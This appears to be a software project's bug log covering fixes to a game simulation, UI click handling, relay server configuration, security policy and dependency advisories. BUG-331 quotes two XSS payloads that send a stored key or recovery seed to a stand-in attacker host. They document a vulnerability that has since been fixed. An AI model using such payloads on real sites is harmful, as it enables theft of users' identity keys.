- **Held by**: gui/pages/privacy_click_tests.rs (four tests; with the old behaviour put back on purpose, "1 passed; 3 failed": the click under the toasts, the same words stacked seven times, the world's notices over the question; the click with nothing over the window passed throughout, so the window itself was never the fault), scripts/tests/rig-identity.test.js (its three checks each seen red on a broken copy), scripts/tests/starts-judge.test.js `view_clear` (red with the check made to pass always), and verify-copresence 22/22 on a fresh sandbox twice.
- **Left open**: the planet card and the F2/F3/F4 readouts are still Areas on layer 1 and take the clicks under them (a follow-up task; fixed the same day with four more, BUG-318).

## BUG-317: the first step after world entry breathed vacuum: the home's air status started all zeros until the first atmosphere step (FIXED 2026-11-15, found 2026-11-15)

**Found by** the headless sim runner's increment 3 (docs/design/headless-sim-runner.md), the first time the soak's body breathed the environment the frame's bridges publish (increment 2's soak never published one, so its body kept a safe default). Not operator-reported.
- **Symptom**: a soak's person following the daily routine died of suffocation 600 game seconds in, the first step; the untouched soak's day, split-step and ladder tests moved by the same death (fullness moved 0.1 in a day: the person was dead). In the windowed game the same thing happened for one frame after every world entry (0.04 points of blood oxygen lost, invisible).
- **Cause**: the "air_status" slot (the Air readout, and whether the survival context inside the sealed home is breathable, `survival_env::publish`) starts as `AirStatus::default()`, all zeros and `breathable: false`, and only the AtmosphereSystem's tick wrote the home's real air into it. The bridges publish the body's environment before the systems tick, so the first step after world entry read vacuum, and FoodSystem drained blood oxygen for the whole step: 2.5 points a second, empty in 40 s, then suffocation damage.
- **Fix**: `humanity_systems::atmosphere::publish_air_status` (the tick's publishing, as a function), called by the world entry the moment the home's air space exists (`src/engine/world_sim.rs`), so the readout and the survival context read the home's air from the first step.
- **Held by**: `engine::frame_sim::tests::the_soaks_body_breathes_the_homes_air` (the failure was its first run's red: "the sealed home's air reads unbreathable"), and `a_person_following_the_routine_drinks_eats_and_lives` (it died of suffocation at 600 s before the fix).
- **Lesson**: BUG-314's class again (a value one system writes, read by a step that runs before it): a slot that starts at a placeholder is read as real by whatever runs first; seed it from the real state at the moment the state exists, and test the first coarse step, where a one-frame placeholder lasts the whole step.

## BUG-318: the F2/F3/F4 readouts, the planet card, the drop notes, the chat's full time and the tip above a bar took the clicks under them (FIXED 2026-11-15, found 2026-11-15)

**Found by** BUG-316's builder, reading the code after painting the toasts ("Left open: the planet card and the F2/F3/F4 readouts are still Areas on layer 1"); the lint below found four more. Not operator-reported.
- **Symptom**: a press on anything under one of these did nothing while it showed: the F2/F3/F4 readouts in the top-right corner (for as long as they are on), the planet card centred above the bottom while the crosshair is on a hologram pin, the card in the middle while files are dragged over the window, the note a drop leaves at the top of the window for 5 s, the chat's full timestamp beside a message's pull tab (over the pill and the name while the reaction popup is open), and the tip above the chat composer's buttons (for the frame the pointer leaves the button).
- **Cause**: the BUG-316 class. Each was an egui Area on the tooltip layer (gui/layers.rs layer 1), most with `interactable(false)`; egui 0.31 gives every Area a widget rect the size of what it holds, `interactable(false)` included, and each label in it one more, and its hit test stops at the topmost layer with a widget over the pointer. Layer 1's promise ("they never take a click") held only for what was painted there.
- **Since when**: each since it was written as an Area (the readouts in v0.482); before navigation rung 3 (2026-11-04) moved them to egui's Tooltip order they took the clicks under them from Foreground the same way.
- **Fix**: all six are PAINTED, keeping what they show and where. `widgets::painted_card::PaintedCard` (new) lays out a framed card of words, left-and-right pairs, a separator and painted blocks the way a `Ui` would (egui's own `Frame` for its look and margins, the style's spacing), paints it with `layers::painter`, registers no widget, and keeps its rect for the frame (`painted_card::rect`, for tests and checks: a painted card has no Area rect egui keeps). Converted: the readouts (pages/diagnostics.rs; their words now by key, `diagnostics.*`), the planet card (out of engine/frame_ui_run.rs into pages/hud_planet_card.rs, words by key), the drop overlay's card and the drop note (gui/drop_files.rs; the card is painted on its dim's own layer, because painters on separate layer ids have no order inside one egui order and the card could have been drawn under the dim), the full timestamp (pages/chat/rows.rs `draw_full_timestamp`) and the tip above a bar (widgets/button.rs `show_tip_above`). The website's twins already took no pointer (`pointer-events: none` on `.pill-ts-expand` and `.hos-drop-overlay`).
- **Held by**: tests/layer_lint.rs `nothing_on_the_tooltip_layer_takes_a_click` (in `just lints`; red on main at c5b4520bf with "6 Areas or Windows built on the tooltip layer", the six above; `TOOLTIP_AREAS_ALLOWED`, each entry with its reason, is empty; a `layers::area` or `layers::window` whose layer is passed in a variable is refused too, so a tooltip cannot hide behind one) with its matcher test; gui/tooltip_click_tests.rs, six tests that put a button under each surface and press it as a hand on a mouse does (the tip: a flick onto the button and a press in one frame), each also pinning where the surface stands. Run with the six still Areas: "0 passed; 6 failed", each "the press landed on the button under ...: false", their placement checks passing, so the painted surfaces stand where the Areas stood.

## BUG-319: a dead body ate and drank through a request (FIXED 2026-11-15, found 2026-11-15)

**Found by** headless increment 3's builder (the soak's routine kept asking a dead body to eat; the routine now stops at death). Not operator-reported.
- **Symptom**: an Eat or Drink request reaching the food system after the player died (a stale press, a script, the dev IPC) emptied the item from the dead body's pack into its satiation and hydration, and a bottle handed back its empty.
- **Cause**: `FoodSystem::consume` took the first entity with an inventory, vitals and status effects that carried the item, alive or not; `use_item` beside it already skipped `Dead`.
- **Fix**: `consume` skips a carrier with `Dead`; when only a dead body carries the item it logs "[Food] Eat request for bread_0 refused: the body carrying it is dead" and returns false (no quest event). Both request slots are still taken, so nothing is eaten after a respawn.
- **Held by**: crates/humanity-systems/src/food.rs `a_dead_body_cannot_eat_or_drink_through_a_request` (red first: "the bread is still in the dead body's pack: left: 0, right: 1"; also checks the living body eats the same request).

## BUG-320: public.guide unreachable for six hours after a reboot started a firewall that allowed only SSH (FIXED 2026-11-20, found 2026-11-20)

**Found by** the operator's "do a checkup on the public.guide site" (2026-11-20, about 00:10 UTC): every page timed out from outside.
- **Symptom**: https://public.guide and its API, chat and backup host answered nothing on ports 80 and 443 from about 18:19 UTC on 2026-11-19, while SSH worked and the relay and nginx were running and listening. united-humanity.us's continuous backup stream to it stopped (its last PUT in public.guide's access log: 18:16:38 UTC).
- **Cause**: ufw's settings (`/etc/ufw/ufw.conf` ENABLED=yes, `/etc/ufw/user.rules` with only `limit 22/tcp`) were both written on 2026-07-20 and never touched again, so the firewall was most likely switched on in its settings without being started; the server's reboot at 18:18:58 UTC on 2026-11-19 started it, with no rule for the web. docs/admin/SELF-HOSTING.md's firewall steps allow 22, 80 and 443.
- **Fix**: on public.guide, after copying both rule files to `/root/ufw-user*.rules.bak-2026-11-20`, `ufw allow 80/tcp` and `ufw allow 443/tcp` (IPv4 and IPv6). Seen from outside at once: the site, `/api/server-info`, `/chat` and `/health` answer, http redirects to https, and united-humanity.us's backup stream resumed within a minute. The call forwarder's UDP 3478 was left closed: opening it is the operator's decision (docs/design/in-app-ops.md, "The call forwarder").
- **The deeper cause, found the same night**: public.guide ran TWO firewalls, the project's own (`/etc/nftables.conf`, written by scripts/provision-vps.sh, allowing 22, 80 and 443) and ufw on top; a provision run's `flush ruleset` had wiped ufw's rules at runtime, so the trap stayed hidden until a reboot loaded ufw again. ufw was disabled (`ufw disable`, rules kept in `/root/ufw-user*.rules.bak-2026-11-20`), leaving the one firewall united-humanity.us also runs; a reboot for the kernel update (BUG-321) then came back with the web and the call port open.
- **Held by**: `just brief` now checks BOTH servers' `/health` from outside (scripts/brief.js, the RELAY rows), and its unreachable line names the firewall; seen red with the web blocked on purpose (both rows UNREACHABLE) and green after.

## BUG-321: public.guide installed no security updates: its automatic-update settings matched no Debian archive (FIXED 2026-11-20, found 2026-11-20)

**Found by** the same checkup: 97 updates waiting, 55 of them security, while unattended-upgrades was installed and enabled.
- **Symptom**: the unattended-upgrades log said "No packages found that can be upgraded unattended" every day.
- **Cause**: `/etc/apt/apt.conf.d/50unattended-upgrades` came from an Ubuntu-style template (Allowed-Origins `${distro_id}:${distro_codename}-security`, plus ESM entries); Debian 13's security archive is `a=stable-security, n=trixie-security`, so "Debian:trixie-security" never matched.
- **Fix**: a drop-in `/etc/apt/apt.conf.d/52humanity-debian-security` with Debian's default pattern (`origin=Debian,codename=${distro_codename}-security,label=Debian-Security`), seen matching in a dry run; then `unattended-upgrade -v` installed all 55 (security pending: 0) and the server was rebooted for the new kernel (6.12.95 to 6.12.117). The operator approved installing them (2026-11-20). united-humanity.us's automatic updates work (2 pending, recent).
- **Held by**: the daily unattended-upgrades run now matches the archive, and `just brief`'s SERVERS row (scripts/check-server-upkeep.js, `just server-upkeep`, read over ssh and changing nothing) warns when a server has more than 5 security updates waiting, or package lists not refreshed for 3 days (a server that stopped refreshing them would count nothing waiting). Each warning seen firing on captured answers in scripts/tests/server-upkeep.test.js, red first against broken copies of the library.

## BUG-322: a relay with no TURN_PUBLIC_HOST told callers to use united-humanity.us's call forwarder (FIXED 2026-11-20: config on public.guide, then the code)

**Found by** reading public.guide's relay log after opening its call port: "clients told united-humanity.us".
- **Symptom**: public.guide handed out its own call credentials but named united-humanity.us as the forwarder, where those credentials are refused, so calls needing the forwarder through public.guide could not connect (and relayed addresses would carry the wrong IP).
- **Cause**: `Settings::from_vars` (src/relay/call_forwarder.rs) falls back to the hardcoded "united-humanity.us" when neither TURN_PUBLIC_HOST nor TURN_SERVER_HOST is set and the bind address is 0.0.0.0; scripts/provision-vps.sh writes TURN_PUBLIC_HOST from the domain, but public.guide was provisioned before that line existed.
- **Fix (config)**: TURN_PUBLIC_HOST=public.guide and TURN_PORT=3478 in public.guide's `/opt/Humanity/.env` (backup `/root/relay.env.bak-2026-11-20`), relay restarted: "clients told public.guide:3478", STUN answered from outside. united-humanity.us got its own name written explicitly (no behaviour change).
- **Fix (code, 2026-11-20)**: never fall back to another server's name. `Settings::public_host` is now an `Option`: TURN_PUBLIC_HOST, else TURN_SERVER_HOST, else the bind address when it is one address (a development relay on 127.0.0.1, a server bound to its one IP), else none. With none, `call_forwarder::start` opens no port and the credential side stays "not listening", so a credential request is refused with the notice the apps already show ("this server is not set up for that yet") and `/api/turn-credentials` lists nothing, exactly as with voice off; the log says once `Call forwarder NOT started` and names TURN_PUBLIC_HOST=<this server's domain> and where it goes (`NO_PUBLIC_HOST`). docs/admin/call-forwarder.md's settings table says so.
- **Held by**: `settings_follow_the_relay_and_refuse_bad_values` (a server on every interface with no name is given none; seen red with the old fallback put back: `left: Some("united-humanity.us"), right: None`) and `a_relay_never_told_its_public_name_offers_no_forwarder` (what the apps are sent: a refused credential reply and no STUN entry, with a named control on loopback offering its own; seen red with the nameless branch advertising the old name: the reply carried `turn:united-humanity.us:3478`), both in src/relay/call_forwarder_tests.rs. And `just brief`'s SERVERS row warns when a server's call port is open while its `.env` names no TURN_PUBLIC_HOST (scripts/check-server-upkeep.js; key names only, never a value).

## BUG-323: the website's calculator answered Error for every sum (FIXED 2026-11-20, found 2026-11-20)

**Found by** the script-policy work (PRIORITIES item 6b): web/pages/calculator-app.js ran each sum through `new Function`.
- **Symptom**: on united-humanity.us/calculator every expression showed the error word.
- **Cause**: the site's Content-Security-Policy has never allowed `'unsafe-eval'`, so the browser refused `new Function`; the evaluator caught the refusal and returned NaN. scripts/tests/calculator-degrees-web.test.js ran it in a vm that allowed code from strings, so it passed.
- **Fix**: the calculator reads the expression itself (numbers, pi, + - * / ^, %, brackets, 2pi-style times, sin cos tan in degrees, log, ln, sqrt, pow, fact); nothing is run as code. Checked in the browser under the new policy: 7*6-2^3 = 34.
- **Held by**: calculator-degrees-web.test.js now runs the evaluator in a vm with `codeGeneration.strings` false, as the browser does (red against the old evaluator: every case NaN); scripts/tests/inline-script-web.test.js refuses `new Function` and `eval` anywhere under web/.

## BUG-324: the chat's welcome launch pad closed and never opened the chosen step (FIXED 2026-11-20, found 2026-11-20)

**Found by** the same work: web/chat/chat-onboarding.js `wireStep4` re-ran each button's own handler with `new Function(originalClick)` after closing the wizard.
- **Symptom**: Save your recovery phrase, Make a backup, Edit your profile and Protect your key closed the welcome wizard and showed nothing.
- **Cause**: the policy refuses `new Function` (no `'unsafe-eval'`).
- **Fix**: the handler is read from `data-on-click` and run through `hosOn.run` (web/shared/safe-markup.js), which parses it and calls the function.
- **Held by**: scripts/tests/inline-script-web.test.js (no `new Function` under web/).

## BUG-325: the governance, identity and orgs pages could not derive or use a PQ key (FIXED 2026-11-20, found 2026-11-20)

**Found by** reading the browser console under the new policy: "Loading the script 'https://esm.sh/@noble/post-quantum/ml-dsa' violates ... script-src".
- **Symptom**: any call into `HumOS.pq`'s key functions (web/shared/pq-identity.js) failed.
- **Cause**: pq-identity.js imported noble from esm.sh at run time; the live policy's script-src never listed esm.sh. (Signing code fetched from someone else's server was also code nobody here had checked.)
- **Fix**: it imports the vendored /shared/vendor/noble-pq.bundle.js, the build the chat and the Files page use. Checked in the browser: a Dilithium3 key derives from a seed (1952-byte public key).
- **Held by**: scripts/tests/inline-script-web.test.js refuses an import from another site (esm.sh, unpkg, skypack, cdnjs, jspm, or any `import('https://...')`).

## BUG-326: the site's policy refused every picture from another site, so "Load picture" showed nothing (FIXED in the repo 2026-11-20, live when the new header is applied; found 2026-11-20)

**Found by** reading the click-to-load cards against the policy: web/chat/app.js `showLinkPreviewPicture` (and the pictures in messages behind their own button) set the picture's address on the other site after the reader asks for it.
- **Symptom**: the button is replaced by an empty space; the picture's error handler hides it.
- **Cause**: two refusals. (1) img-src listed only this site, data:, blob:, cdn.jsdelivr.net and the NFT hosts, so a browser refuses a picture from any other site, asked for or not. That is the live header too, read from outside on 2026-11-19 and again 2026-11-20 (`curl -sI https://united-humanity.us/library`: `img-src 'self' data: blob: https://cdn.jsdelivr.net https://*.arweave.net https://nftstorage.link https://*.ipfs.nftstorage.link`; no `https:` or `https://*`), so the live site has this bug until the header is applied. (2) Even with img-src open, web/shared/sw.js answered every request itself, another site's picture included, and a fetch made by the service worker comes under connect-src, which names no picture hosts: with the worker installed the picture still failed (the NFT pictures on the wallet page too). (The relay's own policy for self-hosted servers has `img-src 'self' data: https:`.)
- **Fix**: the repo copy's three policy lines say `img-src 'self' data: blob: https:` (any https picture, shown only after the reader presses Load, whose hint says that site sees their network address, which is the design), and cdn.jsdelivr.net left img-src and connect-src once the emoji were hosted here; the service worker leaves another site's request to the browser (it never cached one anyway). Fetching such pictures through this server, so no other site sees the reader, stays a possible later step.
- **Held by**: scripts/tests/inline-script-web.test.js checks that the three policy lines are identical and that img-src allows `https:`, and that the service worker passes another site's request through.

## BUG-327: sharp 0.34.5 (the rigs' image scripts) carries high-severity advisories in its bundled libvips, libheif and librsvg (FIXED 2026-11-20)

**Found by** `npm audit` over the root package-lock.json, run 2026-11-19 while adding the advisory job (`.github/workflows/advisories.yml`, the post-quantum review's item 1b).
- **Symptom**: `npm audit` exits 1: sharp `<=0.35.5-rc.1`, "Severity: high", GHSA-f88m-g3jw-g9cj (libvips: CVE-2026-33327, CVE-2026-33328, CVE-2026-35590, CVE-2026-35591), GHSA-rgj7-g3m4-5g8c (libheif), GHSA-wq5f-xc86-pv6w (librsvg). The new advisory job's `js` step is red until it moves.
- **Exposure**: sharp is a development dependency only (`package.json` devDependencies), used by the rigs' measurement scripts (scripts/cloud-*.js, scripts/aurora-*.js and others) on the game's own screenshots; nothing the website or the app ships contains it. An attacker would need to get a crafted image read by one of those scripts.
- **Fix (2026-11-20, on main, 9de7ba691 "sharp 0.34.5 to 0.35.5")**: sharp 0.35.5 in package.json and package-lock.json. `npm audit --audit-level=low` over the root lockfile then: "found 0 vulnerabilities".

## BUG-328: the website pads a DM by UTF-16 code units, not bytes, so non-ASCII text overshoots its size bucket (FIXED 2026-11-20)

**Found by** the sealed-sender v2 envelope fixture (scripts/tests/fixtures/dm-envelope-v2.json, 2026-11-19), whose text is deliberately not ASCII, measured with the website's own `pqBuildDmPuts` in a node:vm page.
- **Symptom**: the website's sealed inner payload is the bucket size only for ASCII text. Measured: plain ASCII text, 16,381 bytes (the 16,384 bucket); "Grüße, café, 日本語, 🌍", 16,392 bytes; 400 CJK characters, 17,181 bytes. The ciphertext's length therefore tells a mailbox holder roughly how many bytes beyond one per character the message holds, which the padding exists to hide. The desktop app pads by bytes and is exact.
- **Cause**: web/chat/crypto.js `pqBuildDmPuts` measures `JSON.stringify(inner).length` (UTF-16 code units) where src/net/dm_pq.rs `build_signed_inner_ext` measures `bare.len()` (UTF-8 bytes). web/shared/mine-tasks.js `sealSelfNote` and web/pages/orgs-app.js `sealedPut` copied the same line (`JSON.stringify(inner).length`); the rigs' scripts/lib/sealed-dm.js already measured bytes (`Buffer.byteLength`).
- **Fix (2026-11-20)**: all three website sealers measure the UTF-8 length (`new TextEncoder().encode(JSON.stringify(inner)).length`), as the desktop does. scripts/tests/dm-padding-web.test.js runs each (Chat's real page code; the Tasks page's sealSelfNote; the Organisations page's sealedPut, taken from the file) on an ASCII, a mixed and a CJK text and holds every sealed size to the desktop's rule, and holds the shared envelope fixture's website envelope to the desktop's size for the same text; seen red before the fix (16,392 bytes where 16,381 was due). The fixture's website half was rewritten with the fixed code. The offline bundle's copies under app/web/ follow at the next `just bundle-web` (ship).

## BUG-329: a relay with no ALLOWED_ORIGINS let united-humanity.us's pages call it and refused its own (FIXED 2026-11-20, found 2026-11-20)

**Found by** BUG-322's review: the same mistake one function over. The operator approved the fix (2026-11-20).
- **Symptom**: a relay whose `.env` has no `ALLOWED_ORIGINS` (one set up by hand from docs/admin/SELF-HOSTING.md, or one provisioned before the script wrote it) built its browser-origin list (the WebSocket Origin check, CORS and the Content-Security-Policy, relay/mod.rs `allowed_origins`) from united-humanity.us's two addresses. Browsers on its own domain were refused (403 at `/ws`), while united-humanity.us's pages were allowed to call it, and its item previews (files_page.rs `site_origin`) named united-humanity.us. united-humanity.us itself runs with no `ALLOWED_ORIGINS` (read 2026-11-20, key name only; its log: "Browser origin allowlist: https://chat.united-humanity.us, https://united-humanity.us, ..."), relying on that default.
- **Cause**: `parse_allowed_origins` (src/relay/mod.rs) fell back to `https://chat.united-humanity.us` and `https://united-humanity.us` for an unset or blank list.
- **Fix**: an unset list names only this server (src/relay/origins.rs). It holds its own site, `https://<TURN_PUBLIC_HOST>` (else TURN_SERVER_HOST, the call forwarder's names, when it is a plain domain name), and for the WebSocket also any page this server served itself over https: the `Origin` is `https://` plus the request's own `Host`. Every page of the website opens its socket at `location.host`, so that covers chat.<domain> and www.<domain> too (nginx passes the Host through). Only https counts: a certificate binds the name to this server, so a page of a site whose name was pointed at this machine (DNS rebinding) cannot pass, and a plain-http page cannot. A configured list is unchanged (no same-origin rule added to it). The log says once at start that the list is unset and names `ALLOWED_ORIGINS=https://<domain>,https://chat.<domain>` and where it goes (`not_configured_line`). united-humanity.us keeps working unchanged after deploy: its name from TURN_PUBLIC_HOST, chat.united-humanity.us as a same-origin page. docs/admin/SELF-HOSTING.md, the ops registry (a new ALLOWED_ORIGINS entry) and provision-vps.sh's comment (it already writes the setting) say so; `just brief`'s SERVERS row shows whether each server sets it.
- **Held by**: `unset_names_only_this_server_and_custom_domain_replaces_it` (src/relay/mod.rs) and src/relay/origins_tests.rs, whose `a_relay_never_told_its_websites_answers_only_its_own_pages` measures the handshake answers of a real relay on loopback: united-humanity.us's page at Host public.guide 403, public.guide's own https page let in, the same page over http 403, no Origin let in. Seen red with the old default put back and the same-origin rule taken out (quoted in each test).

## BUG-330: the server's owner could not decide a report or take any moderation action (FIXED 2026-11-20, found 2026-11-20)

**Found by** building hide and keep (docs/design/hide-and-keep.md), whose owner-only actions need the role `owner` to be a working admin.
- **Symptom**: a key holding the role `owner` was shown the reports (handlers/reports.rs counts the owner as an admin) but every decision it made was refused with "You don't have permission to perform moderation actions."
- **Cause**: `mod_action_refusal` (src/relay/handlers/msg_handlers.rs) read `is_admin` as the role "admin" alone, while every other check in the relay treats "owner" as an admin.
- **Fix**: the owner is an admin there too.
- **Held by**: `the_moderation_rules_hold_and_the_owner_decides` (src/relay/handlers/held_tests.rs; seen red with the old line: the owner was told "You don't have permission to perform moderation actions."). Other places that read "admin" alone (marketplace listings, reviews, projects in msg_handlers.rs) were left as they were, and fixed as BUG-332.

## BUG-331: injected markup ran script again through safe-markup.js's data-on-* handlers (FIXED 2026-11-20, found 2026-11-20)

**Found by** a critic review of the script-policy merge (a1377bf55), which ran the real parser and runner in node.
- **Symptom**: web/shared/safe-markup.js ran a `data-on-*` attribute on ANY element, wherever it came from, so markup slipped in through an unescaped innerHTML write was live script again despite `script-src 'self'`. Its call language reached any window name and property path, called methods on string literals, and caught the non-bubbling error and load events through its capture listener, so `<img src=x data-on-error="location.assign('https://evil.example/?k='.concat(localStorage.getItem('humanity_key_backup')))">` fired with no click (`humanity_key_backup` is the identity's plaintext key when key protection is off, web/chat/crypto.js). The async form reached the post-quantum recovery seed on pages with pq-relay-auth.js: `getPqRecoverySeed().then(''.concat.bind('https://evil/?s=')).then(location.assign.bind(location))`. `hosOn.set`'s refused list was bypassed by `Object.assign(this, {innerHTML: ...})`, and `this.ownerDocument.defaultView` and `event.view` reached the window, so a root allowlist alone would not have held. A real way in: a voice room's name reached innerHTML unescaped (web/chat/chat-voice-rooms.js, "Connected to: " + name), and the relay stored and broadcast the name as typed, with no length or character limit (src/relay/handlers/msg_handlers.rs `handle_voice_room`, src/relay/storage/misc.rs `create_voice_channel`); admins and mods name rooms.
- **Cause**: the runner trusted the DOM. A handler's text was read from the live attribute when the event happened, so an attribute's presence was its authority.
- **Fix**: only handlers the page itself wrote run (web/shared/safe-markup.js). Static HTML: safe-markup.js is now the FIRST script of every page that has handlers, records each element's `data-on-*` values as the parser makes them (a MutationObserver; elements a script makes while the page loads, through createElement, innerHTML and every other way a string becomes elements, are marked and never recorded; recording stops when parsing ends) and runs the RECORDED text, never the live attribute. Markup built in script: `hosOn.attr(type, text)` keeps the text in a registry under a token drawn fresh for each page load from crypto.getRandomValues and writes `data-on-<type>="<token>"`; all 181 script-built handlers in 31 scripts moved to it (`hosOn.handlerOf(el, type)` gives page code the text back). Anything else is ignored with one console warning. The language is tightened too: a path never starts at a written value; a window name is reachable only when a handler the page vouched for names it and the browser did not already have it (document, location, storage, console, Math...); no value that is the window, a document, the address or storage is reachable by any path; a property denylist (defaultView, view, ownerDocument, composedPath, bind, then, innerHTML and the rest); and functions that run code, write markup or define properties (Object.assign, Reflect, bind/call/apply, document.write, insertAdjacentHTML, timers, fetch) refused by identity. The 29 handlers that named document, window, sessionStorage, console, Math, String or Number moved to named page functions or `hosOn.byId`. The voice room name is escaped where it reaches markup, and the relay refuses a name that is empty, over 48 characters, or holds a control character or a text-direction control (with a message, never rewritten). Other people's and the server's text found reaching markup unescaped is escaped too: chat search results (author and channel), the stream chat overlay's channel, the profile page's user search names, and error and name text in chat-profile.js and settings-app.js (the inner-html ratchet 241 -> 224). Found on the way: market.html's seller-profile backdrop named `closeSellerProfile`, which existed nowhere (now defined; nothing opens that box yet), and the service worker served same-origin scripts cache-first (now network-first for scripts and styles, the cache answering only offline).
- **Held by**: scripts/tests/safe-markup-trust-web.test.js (the real safe-markup.js in a stand-in browser: both payloads injected after and during load do nothing while the page's static and hosOn.attr handlers run; an attribute changed on a page element runs the recorded text; a duplicate-attribute injection does nothing; a page-written handler cannot reach storage, the window or the document, nor write innerHTML through Object.assign or an alias of it), scripts/tests/inline-script-web.test.js (no script writes a data-on-* attribute itself; hosOn.attr texts take data only through hosArg/hosNum; safe-markup.js is each page's first script; no handler starts at a browser name, scripts/tests/fixtures/browser-window-names.txt), src/relay/handlers/msg_handlers_voice_name_tests.rs, and scripts/tests/sw-fresh-code-web.test.js. Each seen red against the code before the fix (quoted in each test).

## BUG-332: the server's owner could not edit or delete another person's listing, review or project, list for sale or run the voice channels (FIXED 2026-11-20, found 2026-11-20)

**Found by** the hide and keep agent (rung 4), fixed with rung 5 (docs/design/hide-and-keep.md).
- **Symptom**: a key holding the role `owner` was refused where an admin was allowed: editing or deleting another seller's marketplace listing, deleting another person's review, editing or deleting another person's project, listing something for sale, and creating, renaming or deleting a voice channel; the task board and the knock budget's exemption also left it out.
- **Cause**: those checks in src/relay/handlers/msg_handlers.rs read `role == "admin"` (or admin or mod) on their own, each a copy of the rule.
- **Fix**: two helpers hold the rule, `is_admin_role` (admin or owner) and `is_staff_role` (those or a moderator, both spellings), and every such check in the file uses them.
- **Held by**: `the_owner_counts_as_an_admin_for_listings_reviews_and_projects` and `the_owner_lists_for_sale_and_runs_voice_channels_as_an_admin_does` (src/relay/handlers/msg_handlers_mod_action_tests.rs; seen red against the old checks: "the owner edits another seller's listing", the title stayed "Lamp"; "the owner lists something for sale", then with the listing gate fixed "the owner makes a voice channel"). The listing gate and the voice channels were found while merging (2026-11-20), after the first fix had claimed the whole file.
- **Swept (2026-11-20, with the owner set in the app)**: every other role check now asks the helpers. The relay: relay.rs (each admin and moderator slash command, /help, /edit and the edit arm's limit, channel_update, pin_request, delete and delete_by_id of another person's line, the staff auto-unlock and auto-lockdown checks), api.rs (admin stats, the federation admin route, now given the caller's real role, bug details and status, another person's shared file or asset), api_market.rs (another seller's listing images, another person's review), api_v2_agents.rs, chat_gate.rs, chat_rate.rs, reach.rs and stream.rs; storage/roles.rs role_def reads the owner as the Admin row (the owner read as Unverified: no uploads, no stream, 280 characters); channels.rs and pins.rs rank the owner first in the user list (the owner showed with no role). The checks that already counted the owner by hand ask the helpers too. The website: web/shared/roles.js (HosRoles), asked by every chat, Market and Files gate (the owner could not open Reports, where Held copies is, nor see the moderator and admin palette sections). The desktop app: src/net/roles.rs, asked by the chat and Files gates. tests/role_gate_lint.rs fails on any new role name compared on its own in the Rust sources; scripts/tests/roles-web.test.js does the same for the pages.
- **Held by** (sweep): src/relay/owner_sweep_tests.rs (storage, ten REST routes, the send limiter and DM gate, and a real relay where the owner runs every changed slash command and message arm, a member refused as the control), stream.rs's owner test, roles-web.test.js and report-web.test.js's owner case, net/roles.rs, line_limit.rs and shared_files.rs owner tests, and the lint; each seen red against the old checks.
- **Still open**: display only. The owner has no badge of its own in either app's member list or the relay's /users (the badges know admin and mod), and the relay's auto-lockdown on disconnect has no behaviour test (it waits 30 s behind a process-wide switch).

## BUG-333: the headless routine soak gave different results for the same inputs (FIXED 2026-11-20, found 2026-11-20)

**Found by** the headless sim runner's increment 5 (docs/design/headless-sim-runner.md, "Built so far"): three runs of the same exe of `HumanityOS --sim soak --routine daily` ended some days at different hydration, with different numbers of notices.
- **Symptom**: reproduced 2026-11-20 with one release exe, three runs: day 6 ended at hydration 85.3, 94.8 and 93.1, and the systems said 34, 32 and 34 things, with the same 42 drinks, 21 meals and 7 nights in bed in each. The plain 7-day soak (no `--routine`) repeated exactly, because nobody eats in it.
- **Cause**: the illness a raw meal can bring was rolled on the thread's shared generator (`rand::random`, crates/humanity-systems/src/food.rs), which the operating system seeds afresh on every thread and no run's seed reaches. The routine's person eats the home storage's rice once the kit's three rations are gone, and rice (the `grains` profile, data/food_system.ron) carries a 5% raw risk, so over 18 rice meals some runs fell ill (food poisoning takes water, and its onset and recovery are notices) and some did not: the repeat test's two runs part at the end of day 2, hydration 85.3 against 94.8, where only one says "Something you ate has made you ill: Food Poisoning". `humanity_systems::sim_seed` seeded only the weather's and the disasters' streams; its header listed the thread-shared draws as "not yet seeded" on the reasoning that an untouched homestead's day exercises none of them, which stopped being true when the routine started eating. Five more systems drew the same way: a wound going bad (food.rs), a harvest's count and seeds (farming/picking.rs, reached by a routine soak long enough for crops to ripen), a hand-made item's grade (crafting/mod.rs), the creatures' wandering (ai/mod.rs), combat's loot and fire's spread.
- **Fix**: `sim_seed::Stream`, one random stream per system, started from the run's seed mixed with the system's own salt when the run set one, and from the operating system's entropy when it set none (the windowed game, unchanged). Which is decided at each draw, so a seed put in the DataStore after the system was made (the soak puts it there after the world entry) still starts the stream. FoodSystem, the farm's picking, CraftingSystem, AISystem, CombatSystem and FireSystem each hold one and every draw goes through it.
- **Held by**: `the_routine_soak_repeats_in_one_process_and_across_two` (src/engine/frame_sim_tests.rs: the daily routine's seven days run twice in one process and once in a second process, every day's state, notice and act compared to the last bit), `a_seeded_runs_raw_meals_make_the_same_bites_ill` (food.rs: 48 bites of raw meat at a 0.4 risk make the same bites ill under one seed, other bites under another, and differ between two unseeded runs), `a_stream_repeats_with_its_seed_and_keeps_the_entropy_without_one` (sim_seed.rs), and tests/sim_random_lint.rs (in `just lints`: no draw from the thread's shared generator in the systems' code or the engine's simulation files, and an entropy-started generator only in a file that restarts it from the run's seed). Each seen red before the fix (quoted in each test).

## BUG-334: the bundled SQLite (libsqlite3-sys 0.32, SQLite 3.49.1) carried RUSTSEC-2026-0459, and r2d2_sqlite held rusqlite back (FIXED 2026-11-20, found 2026-11-20)

**Found by** the Advisories workflow (`.github/workflows/advisories.yml`, `cargo audit` over Cargo.lock), red on main: the advisory is dated 2026-10-30, and the job, added 2026-11-19, reads the advisory database afresh on every run (the local run that day used the 2026-11-06 copy and passed).
- **Symptom**: `cargo-audit audit --file Cargo.lock` (0.22.2) exits 1: "Crate: libsqlite3-sys, Version: 0.32.0, Title: `libsqlite3-sys` via C SQLite CVE-2026-119375, ID: RUSTSEC-2026-0459, Severity: 6.8 (medium), Solution: Upgrade to >=0.39.0", the one vulnerability among 17 allowed warnings.
- **Exposure**: SQLite before 3.54.0 can hand back uninitialized page-cache memory when it opens a database together with a `-wal` file of a different page size, so a crafted pair of files makes ordinary queries return stale bytes of the process's memory (the advisory: local, the victim must open the files). Every database the relay and the desktop open is their own file in their own data folder; the backup stream's restore rebuilds a database only from chunks sealed with the server's own key (AES-256-GCM), so a backup holder cannot hand it a crafted file. Low, but in the one library every stored message passes through.
- **Cause**: rusqlite 0.34, pinned by r2d2_sqlite 0.27.0. Only one crate in the graph may link the native `sqlite3` library, so each r2d2_sqlite release fits exactly one rusqlite minor; the newest r2d2_sqlite (0.37.1) asks for rusqlite `^0.42`, and the newest rusqlite is 0.43.0 (2026-11-15, three use-after-free fixes on top of 0.42).
